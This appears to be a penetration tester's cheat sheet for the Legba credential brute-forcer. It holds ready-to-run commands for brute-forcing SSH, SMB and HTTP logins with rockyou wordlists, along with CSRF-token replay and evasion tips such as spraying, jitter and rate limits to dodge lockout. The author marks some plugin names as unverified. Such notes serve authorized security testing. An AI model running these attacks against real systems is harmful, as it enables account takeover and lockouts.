# 🗡️ LEGBA
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR] **A fast, multi-protocol credential brute-forcer written in Rust** (evilsocket) — a modern Hydra/Medusa. One binary attacks SSH, HTTP (basic/forms/NTLM), SMB, RDP, LDAP, Kerberos, databases and more, with success-expressions, session save/resume, rate limiting, CSRF handling and YAML recipes. 🗂️ Section hub → [[🗂️ CREDS_HUB]] · Related → [[💦 09_Password_Spraying]] · [[🐈 09_Hashcat]] Repo: `github.com/evilsocket/legba` · Docs: `legba.evilsocket.net`

> [!WARNING] ⚖️ Authorized use only Online brute-forcing is loud and can lock accounts. Check the lockout policy first, throttle with `--rate-limit` + jitter, and only hit systems you're authorized to test.

---

## 📦 INSTALL

```bash
brew tap evilsocket/legba https://github.com/evilsocket/legba
brew install evilsocket/legba/legba
# …or a precompiled binary from GitHub Releases
legba --list-plugins        # every supported protocol
legba <plugin> --help       # plugin-specific flags (ALWAYS check this per protocol)
```

---

## 🧩 GENERAL SYNTAX

```bash
legba <plugin> --target <TARGET> --username <USER> --password <PASS> [plugin opts]
```

- `--payloads <LIST>` replaces user/pass for single-input plugins (DNS, enum).
- `-C/--combinations <FILE>` feeds `user:pass` pairs (`--separator` to change `:`).

---

## 🎯 TARGETS (`-T, --target`)

|Form|Example|
|:--|:--|
|Single host|`10.10.10.5`|
|Host:port|`10.10.10.5:2222`|
|List|`host1,host2,host3`|
|From file|`@targets.txt`|
|Range|`192.168.1.1-10`|
|CIDR|`192.168.1.0/24`|
|HTTP|a full URL (`http://host:8888/path`) — **port goes in the URL, no port flag**|

---

## 🔑 CREDENTIAL INPUTS (`-U` / `-P`)

|Input|Meaning|
|:--|:--|
|`/path/list.txt`|Wordlist file|
|`@/path/*.txt`|Glob of wordlists|
|`#4-5:0123456789`|Permutations — `#min-max:charset` (charset optional)|
|`[10-999]`|Integer range|
|`[1, 2, 3, 4]`|Integer list|
|`admin`|Constant string|
|`1,[3-5],9`|Combine expressions with commas|
|`{user}`|In a password, expands to the current username|

---

## ⚙️ GLOBAL FLAGS

|Flag|Purpose|
|:--|:--|
|`-I, --iterate-by user\|password`|Loop order (default `user`). `password` = spray|
|`-C, --combinations <FILE>`|`user:pass` pairs (`--separator`)|
|`--concurrency <N>`|Workers (this is the "threads" knob)|
|`--timeout <ms>`|Per-attempt timeout (default 1000)|
|`--retries <N>` / `--retry-time <ms>`|Retry count / wait (default 1 / 1000)|
|`--rate-limit <N>`|Requests/sec — **stay quiet**|
|`-W, --wait <ms>`|Fixed delay per attempt|
|`--jitter-min` / `--jitter-max <ms>`|Randomize delay (evasion)|
|`--single-match`|Stop after the first valid hit|
|`-O, --output <FILE>` + `--output-format text\|csv\|jsonl`|Save results|
|`-S, --session <FILE>`|Save & resume progress (autosaves)|
|`-R, --recipe <YAML>`|YAML recipe for complex auth|
|`-L, --list-plugins` · `-Q, --quiet`|List plugins · quiet|

---

# 🌐 HTTP — DEEP DIVE

> [!info] The mental model Legba doesn't have "GET-form" vs "POST-form" plugins. It has **one generic `http` plugin** where you control three things:
> 
> 1. **`--http-method`** — `GET` (default) or `POST`
> 2. **`--http-payload`** — the data, with `{USERNAME}` / `{PASSWORD}` placeholders
> 3. **`--http-success`** — a boolean **expression** that defines what "logged in" looks like Get those three right and you can brute-force almost any web login.

### The HTTP plugins

|Plugin|Use|
|:--|:--|
|`http.basic`|HTTP Basic auth (the browser popup)|
|`http`|**Generic** — GET/POST login forms, APIs, anything custom|
|`http.form`|Multipart form data|
|`http.ntlm1` / `http.ntlm2`|HTTP NTLM auth (NTLMv1 / v2)|
|`http.enum`|Page/file/directory enumeration|
|`http.vhost`|Virtual-host enumeration|

### 🎯 `--http-success` — the part everyone gets wrong

Default is `"status == 200"`. But most login forms **return 200 whether you succeed or fail** — so you must tell Legba what success really means. Look at a _failed_ vs _successful_ login and key off the difference:

|What success looks like|Expression|
|:--|:--|
|Server redirects after login|`--http-success "status == 302"`|
|Always 200, but failure shows an error string|`--http-success 'status == 200 && !contains(body, "invalid")'`|
|Success shows a specific word|`--http-success 'contains(body, "Dashboard")'`|

Building blocks seen in expressions: `status`, `body`, `contains(body, "...")`, `&&`, `!`.

### 📨 GET vs POST — side by side

```bash
# POST form — method is explicit, payload is the POST body (verbatim: WordPress wp-login)
legba http --username admin --password wordlists/passwords.txt \
  --target http://localhost:8888/wp-login.php \
  --http-method POST \
  --http-success "status == 302" \
  --http-payload 'log={USERNAME}&pwd={PASSWORD}'

# GET form — method DEFAULTS to GET, so payload becomes the query string.
# (field names/paths depend on the target form — inspect it first)
legba http --username admin --password wordlists/passwords.txt \
  --target 'http://TARGET/login' \
  --http-payload 'user={USERNAME}&pass={PASSWORD}' \
  --http-success 'status == 200 && !contains(body, "invalid")'
  
  # checks if logout is there ratheer than using status codes 
  legba http --username admin --password /usr/share/wordlists/rockyou.txt \
  --target http://dc4.local:80/login.php \
  --http-method POST \
  --http-payload 'username={USERNAME}&password={PASSWORD}' --http-success 'contains(body, "Logout")'
```

> [!tip] How to read the form Open the login in Burp/dev-tools and look at the request it sends: the **method** (GET/POST), the **field names** (e.g. `log`/`pwd` vs `username`/`password`), and the **failure response**. Those three map straight onto `--http-method`, `--http-payload`, and `--http-success`.

### 🔐 HTTP Basic (verbatim)

```bash
legba http.basic --username admin --password wordlists/passwords.txt --target http://localhost:8888/
```

### 🪪 HTTP NTLM (verbatim)

```bash
legba http.ntlm2 --http-ntlm-domain example.org --http-ntlm-workstation client \
  --username admin --password wordlists/passwords.txt --target https://localhost:8888/
```

### 🛡️ POST form behind a CSRF token (verbatim)

Legba can fetch a page, scrape the hidden token, and replay it each attempt:

```bash
legba http --username admin --password wordlists/passwords.txt \
  --target http://localhost:8888/ \
  --http-csrf-page http://localhost:8888/ \
  --http-csrf-regexp '<input type="hidden" name="([^\"]+)" value="([^\"]+)"' \
  --http-method POST \
  --http-payload 'user={USERNAME}&pass={PASSWORD}'
```

(Default CSRF regexp is `<input type="hidden" name="(token)" value="([^"]+)"`.)

### 📂 Page/dir enumeration (verbatim)

```bash
legba http.enum --payloads data/pages.txt --target http://localhost:8888/ --http-enum-ext php
```

`{PAYLOAD}` goes in the URL/payload; `--http-enum-ext` default `php`, placeholder `--http-enum-ext-placeholder` default `%EXT%`.

### HTTP-specific flags

|Flag|Purpose|
|:--|:--|
|`--http-method <M>`|GET (default) / POST / PUT …|
|`--http-payload <DATA>`|Query string / POST body / form data (uses `{USERNAME}`,`{PASSWORD}`)|
|`--http-success <EXPR>`|Boolean success expression (default `status == 200`)|
|`--http-headers <H>...`|Extra request headers|
|`--http-ua <UA>`|Fixed User-Agent (random if unset)|
|`--http-follow-redirects`|Follow 3xx|
|`--http-csrf-page` / `--http-csrf-regexp`|Scrape + replay a CSRF token|
|`--http-ntlm-domain` / `--http-ntlm-workstation`|NTLM domain / workstation (default `CLIENT`)|
|`--http-enum-ext` / `--http-enum-ext-placeholder`|Enum extension / placeholder|
|`--proxy <URL>` / `--proxy-auth <U:P>`|Route through a proxy (e.g. Burp)|

---

## 🧰 OTHER PROTOCOLS (same shape)

> [!warning] Verify the exact plugin name before you rely on it  
> **Docs-confirmed names:** `ssh`, `smb`, `dns`, and the whole `http.*` family. These examples use those verbatim.  
> **Pattern only (names NOT yet verified):** the database, kerberos, vnc, rdp, ldap, ftp identifiers below are the _likely_ spellings but I have not confirmed them against the docs. The README lists the supported **families** (SSH, FTP, SMTP, RDP, VNC, SQL databases, NoSQL, LDAP, Kerberos, SAMBA, SNMP, STOMP, MQTT) but not the exact command strings. **Run `legba --list-plugins` on your box for the authoritative list**, and `legba <plugin> --help` for each plugin's real flags (ports, realm, DB name, SSL).

```bash
# CONFIRMED plugin names:
legba ssh --username root  --password rockyou.txt --target 192.168.1.0/24 --session ssh.session
legba smb --target domain.local --username administrator --password wordlist.txt   # verbatim from docs
legba dns --payloads subdomains.txt --target example.com

# PATTERN — confirm each plugin name with `legba --list-plugins` first:
legba <ftp|rdp|ldap|vnc|smtp|snmp|stomp|mqtt> --username admin --password pass.txt --target 10.10.10.5
legba <mysql|mssql|postgres?> --username sa --password pass.txt --target 10.10.10.5
legba <kerberos?> --username admin --password pass.txt --target DC.domain.local
```

---

## ⚡ REFLEXES

> [!example] Field habits
> 
> - 🔇 **Stay quiet:** `--rate-limit 5 --jitter-min 200 --jitter-max 800` beats hammering and tripping lockout.
> - 🧑‍🤝‍🧑 **Spray, don't pound:** `-I password` tries one password across all users per round — dodges per-account lockout. Pair with `--rate-limit`.
> - 🛑 **One and done:** `--single-match` stops at the first valid cred.
> - 💾 **Long run?** always `-S run.session` so a dropped connection doesn't cost progress; rerun the same command to resume.
> - 🕵️ **Debug a web login through Burp:** add `--proxy http://127.0.0.1:8080` and watch exactly what Legba sends.
> - 📦 **Parse it:** `--output hits.jsonl --output-format jsonl` into your loot/notes.

---

> [!INFO] 🗂️ Navigation Section hub → [[🗂️ CREDS_HUB]] · Related → [[💦 09_Password_Spraying]] · [[🍘 CrackMapExec-Flow]] · [[🐈 09_Hashcat]] · [[🌪️ 18Web_Application_Attacks_Fuff]] · Home → [[README]]